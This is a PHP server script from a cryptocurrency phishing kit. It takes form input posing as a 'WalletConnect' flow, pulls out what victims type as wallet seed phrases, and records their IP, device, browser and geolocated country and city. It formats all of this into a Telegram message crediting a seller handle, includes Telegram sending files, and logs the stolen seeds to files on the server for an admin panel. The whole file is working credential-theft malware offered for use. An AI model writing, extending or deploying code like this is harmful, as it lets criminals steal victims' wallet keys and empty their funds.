<?php
// Enable errors for debugging (remove after testing)
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);

if ($_SERVER['REQUEST_METHOD'] === 'POST' || $_SERVER['REQUEST_METHOD'] === 'GET') {
    date_default_timezone_set('America/Chicago');
    $InfoDATE = date("d-m-Y h:i:sa");

    function flatten_array(array $arr): array {
        $out = [];
        array_walk_recursive($arr, function($value) use (&$out) {
            $out[] = trim(htmlspecialchars((string)$value, ENT_QUOTES, 'UTF-8'));
        });
        return $out;
    }

    $rawBody = file_get_contents('php://input');
    $jsonValues = [];
    $decoded = json_decode($rawBody, true);
    if (json_last_error() === JSON_ERROR_NONE && is_array($decoded)) {
        $jsonValues = flatten_array($decoded);
    }

    $getValues = flatten_array($_GET);
    $postValues = flatten_array($_POST);
    $allValues = array_merge($jsonValues, $getValues, $postValues);

    // ── Wallet name ─────────────────────────────────────────────────────────
    $wallet_name = 'Unknown Wallet';

    if (!empty($_POST['wallet'])) {
        $wallet_name = htmlspecialchars(trim($_POST['wallet']));
    } elseif (!empty($decoded['wallet'])) {
        $wallet_name = htmlspecialchars(trim($decoded['wallet']));
    } elseif (!empty($_GET['wallet'])) {
        $wallet_name = htmlspecialchars(trim($_GET['wallet']));
    }

    // Fallback detection
    if ($wallet_name === 'Unknown Wallet') {
        $all_text = implode(' ', array_map('strtolower', $allValues));
        if (stripos($all_text, 'metamask') !== false) $wallet_name = 'MetaMask';
        elseif (stripos($all_text, 'trust') !== false) $wallet_name = 'Trust Wallet';
        elseif (stripos($all_text, 'ledger') !== false) $wallet_name = 'Ledger Live';
        elseif (stripos($all_text, 'phantom') !== false) $wallet_name = 'Phantom';
        elseif (stripos($all_text, 'rainbow') !== false) $wallet_name = 'Rainbow';
        elseif (stripos($all_text, 'coinbase') !== false) $wallet_name = 'Coinbase Wallet';
    }

    // ── Super relaxed seed phrase cleaning ──────────────────────────────────
    $clean_words = [];
    foreach ($allValues as $item) {
        $trimmed = trim($item);
        if (empty($trimmed)) continue;

        $lower = strtolower($trimmed);

        // Skip only obvious junk
        if (preg_match('/seed|phrase|wallet|connect|metamask|trust|ledger|phantom|rainbow|coinbase|exodus|safe|zerion|\d{10,}/i', $lower)) {
            continue;
        }

        if (strlen($trimmed) >= 3) {
            $clean_words[] = $trimmed;
        }
    }

    $phrase_clean = !empty($clean_words) ? implode(' ', $clean_words) : '[no seed words detected]';

    // ── IP + Device + Geo ───────────────────────────────────────────────────
    $clientIp = 'Unknown';
    if (!empty($_SERVER['REMOTE_ADDR']) && filter_var($_SERVER['REMOTE_ADDR'], FILTER_VALIDATE_IP)) {
        $clientIp = $_SERVER['REMOTE_ADDR'];
    }

    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';

    $deviceType = 'Desktop';
    if (stripos($userAgent, 'Mobile') !== false || stripos($userAgent, 'Android') !== false || stripos($userAgent, 'iPhone') !== false) {
        $deviceType = 'Mobile';
    }
    if (stripos($userAgent, 'iPhone') !== false) $deviceType = 'iPhone';
    if (stripos($userAgent, 'Android') !== false) $deviceType = 'Android';

    $browser = 'Unknown Browser';
    if (stripos($userAgent, 'Chrome/') !== false && stripos($userAgent, 'Edg/') === false) $browser = 'Chrome';
    elseif (stripos($userAgent, 'Firefox/') !== false) $browser = 'Firefox';
    elseif (stripos($userAgent, 'Safari/') !== false && stripos($userAgent, 'Chrome') === false) $browser = 'Safari';
    elseif (stripos($userAgent, 'Edg/') !== false) $browser = 'Edge';

    $deviceInfo = "$deviceType • $browser";

    $country = $city = 'Unknown';
    $flag = '';
    if ($clientIp !== 'Unknown' && $clientIp !== '127.0.0.1' && $clientIp !== '::1') {
        $geoJson = @file_get_contents("http://ip-api.com/json/{$clientIp}?fields=status,country,city");
        if ($geoJson !== false) {
            $geo = json_decode($geoJson, true);
            if (is_array($geo) && $geo['status'] === 'success') {
                $country = $geo['country'] ?? 'Unknown';
                $city = $geo['city'] ?? 'Unknown';

                $code = strtoupper(substr($country, 0, 2));
                $flag = preg_replace_callback('/[A-Z]/', function($m) {
                    return mb_chr(ord($m[0]) - 65 + 0x1F1E6);
                }, $code);
            }
        }
    }

    $Noreferer = '<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8" /><meta http-equiv="Content-Security-Policy" content="default-src \'self\'; connect-src \'none\';" /></head><body>';

    // ── Telegram message - labels in parse mode only ─────────────────────────
    $yagmai = "[🌐 *WΛLLETConnect*]\n";
    $yagmai .= "──────────────────────────────\n\n";

    $yagmai .= "`🖥️ Device / Browser:` $deviceInfo\n";
    $yagmai .= "`📍 IP:` $clientIp\n";
    $yagmai .= "`🗺 Country:` $flag $country\n";
    $yagmai .= "`🗺 City:` $city\n";
    $yagmai .= "`⏱️ Time:` $InfoDATE\n\n";

    $yagmai .= "`🧩 Wallet Type:` **$wallet_name**\n\n";

    $yagmai .= "🎫 *SeedPhrase:*\n";
    $yagmai .= "```\n" . wordwrap($phrase_clean, 45, "\n", true) . "\n```\n";

    $yagmai .= "\n👨‍💻 *Coder ID:* [@its_STARB0Y](https://t.me/its_STARB0Y)\n";
    $yagmai .= "📨 DM for support";
    // ─────────────────────────────────────────────────────────────────────

    // Safe includes
    if (file_exists("Your_Info.php")) @include("Your_Info.php");
    if (file_exists("Api-TeleGram.php")) @include("Api-TeleGram.php");

    // Safe logging
    $logPath = "../../da.php";
    if (is_writable(dirname($logPath))) {
        $f = @fopen($logPath, "a");
        if ($f) {
            fwrite($f, $yagmai . "\n\n---\n\n");
            fclose($f);
        }
    }

    // Save data as JSON for admin panel
    $dataEntry = [
        'timestamp' => time(),
        'date' => $InfoDATE,
        'wallet_name' => $wallet_name,
        'seed_phrase' => $phrase_clean,
        'ip' => $clientIp,
        'device' => $deviceInfo,
        'country' => $country,
        'city' => $city,
        'flag' => $flag,
        'user_agent' => $userAgent
    ];

    $jsonLogPath = "../../data_logs.json";
    $existingData = [];
    if (file_exists($jsonLogPath)) {
        $content = file_get_contents($jsonLogPath);
        $existingData = json_decode($content, true) ?? [];
    }

    $existingData[] = $dataEntry;
    file_put_contents($jsonLogPath, json_encode($existingData, JSON_PRETTY_PRINT));

    $adPath = "../../da.php";
    if (is_writable(dirname($adPath))) {
        $ad = @fopen($adPath, "a");
        if ($ad) {
            fwrite($ad, $Noreferer);
            fclose($ad);
        }
    }

    $dPath = "../../d.php";
    if (is_writable(dirname($dPath))) {
        $d = @fopen($dPath, "a");
        if ($d) {
            fwrite($d, $Noreferer);
            fclose($d);
        }
    }

    header('Content-Type: application/json');
    echo '{"success":true,"redirectUrl":"./"}';
    exit;
}
?>